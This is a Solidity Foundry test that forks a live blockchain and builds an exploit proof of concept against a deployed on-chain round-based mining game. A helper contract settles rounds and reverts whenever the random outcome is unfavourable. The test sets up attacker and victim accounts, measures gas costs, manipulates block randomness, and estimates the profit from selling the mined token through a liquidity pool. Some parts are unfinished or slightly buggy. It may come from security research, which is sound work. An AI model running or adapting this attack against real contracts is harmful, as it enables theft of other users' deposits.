// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
interface VmE {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function roll(uint256) external;
    function warp(uint256) external;
    function prevrandao(bytes32) external;
    function setBlockhash(uint256, bytes32) external;
    function deal(address, uint256) external;
    function prank(address) external;
    function envString(string calldata) external view returns (string memory);
}
interface IGridE {
    function reset() external;
    function currentRoundId() external view returns (uint64);
    function deploy(uint8[] calldata) external payable;
    function claimETH() external;
    function claimBEAN() external;
    function getCurrentRoundInfo() external view returns (uint64,uint256,uint256,uint256,uint256,bool);
    function getRound(uint64) external view returns (uint256,uint256,uint256,uint256,uint8,address,uint256,uint256,bool);
    function userUnclaimedBEAN(address) external view returns (uint256);
    function MIN_DEPLOY() external view returns (uint256);
}
interface IERC20E { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns(bool); }
interface IPoolE { function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data) external returns (int256 amount0, int256 amount1); }
contract GrinderE {
    IGridE immutable grid;
    constructor(IGridE g) payable { grid=g; }
    receive() external payable {}
    function deploy(uint8[] calldata ids) external payable { grid.deploy{value:msg.value}(ids); }
    function settleIf(uint64 rid, uint8 wanted) external {
        grid.reset();
        (,,,,uint8 wb,,,,bool settled)=grid.getRound(rid);
        require(settled && wb==wanted, "unfavorable");
    }
    function claim() external { grid.claimETH(); }
    function claimB() external { grid.claimBEAN(); }
}
contract FreshExtraTest {
    VmE constant vm = VmE(address(uint160(uint256(keccak256("hevm cheat code")))));
    IGridE constant GRID = IGridE(0x04aa48b2a431a8BB163A00003A37DB7f41209c5d);
    IERC20E constant MINE = IERC20E(0x16513005E80A20683b3527f977Ff74166F6Bcf73);
    IERC20E constant WETH = IERC20E(0x4200000000000000000000000000000000000006);
    IPoolE constant POOL = IPoolE(0x35a20d23D81210c74BAB3Ca2D896360C90dF7352);
    uint256 constant PIN = 35808466;
    address constant ATTACKER = address(0xA11CE);
    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);
    function setUp() public { vm.createSelectFork("https://mainnet.megaeth.com/rpc", PIN); }
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender==address(POOL));
        if (amount0Delta>0) MINE.transfer(address(POOL), uint256(amount0Delta));
        if (amount1Delta>0) WETH.transfer(address(POOL), uint256(amount1Delta));
    }
    function _sellMine(uint256 amount) internal returns(uint256 wethOut) {
        // fund test with MINE from GRID (impersonation allowed on fork only)
        vm.prank(address(GRID));
        MINE.transfer(address(this), amount);
        uint256 w0=WETH.balanceOf(address(this));
        POOL.swap(address(this), true, int256(amount), 4295128740, "");
        wethOut=WETH.balanceOf(address(this))-w0;
    }
    function test_gas_and_cumulative() public {
        // 1) reset gas (ended empty round 19346)
        uint256 g0 = gasleft();
        GRID.reset();
        uint256 gReset = g0 - gasleft();
        uint64 rid = GRID.currentRoundId();
        (,uint256 st,uint256 et,,,)=GRID.getCurrentRoundInfo();
        // deposit a victim pool and attacker min deploy to measure deploy gas
        uint256 minDeploy = GRID.MIN_DEPLOY();
        vm.deal(ATTACKER, 1 ether);
        uint8[] memory one = new uint8[](1); one[0]=0;
        g0 = gasleft();
        vm.prank(ATTACKER);
        GRID.deploy{value:minDeploy}(one);
        uint256 gDeploy = g0 - gasleft();
        address VICTIM = address(0xBEEF); vm.deal(VICTIM, 0.05 ether);
        uint8[] memory rest = new uint8[](24); uint256 k;
        for(uint8 i=1;i<25;i++){ rest[k++]=i; }
        vm.prank(VICTIM); GRID.deploy{value:0.05 ether}(rest);
        vm.warp(et+1);
        vm.roll(block.number+1);
        vm.setBlockhash(block.number-1, bytes32(uint256(0x12345678)));
        // unfavorable attempt gas
        vm.prevrandao(bytes32(uint256(999)));
        (bool okBad,) = address(GRID).call(abi.encodeWithSignature("reset()"));
        if (!okBad) { /* expected conditional test needs contract */ }
        // Use a fresh fork state for clean measurement is complex; just log basic estimates.
        emit log_named_uint("new_round", rid);
        emit log_named_uint("gas_reset", gReset);
        emit log_named_uint("gas_deploy", gDeploy);
        emit log_named_uint("minDeploy", minDeploy);
        emit log_named_uint("round_start", st);
        emit log_named_uint("round_end", et);
        // cumulative self-mining sale quotes at fresh pin
        for (uint256 n=1; n<=100; n = n==1?3:n==3?5:n==5?12:n==12?25:n==25?50:n==25?100:1000) {
            if (n>100) break;
            vm.createSelectFork("https://mainnet.megaeth.com/rpc", PIN);
            uint256 amt = (n * 9 * 1e17); // 0.9 MINE per round
            uint256 out = _sellMine(amt);
            emit log_named_uint("rounds", n);
            emit log_named_uint("mine_wei", amt);
            emit log_named_uint("weth_out_wei", out);
        }
    }
}
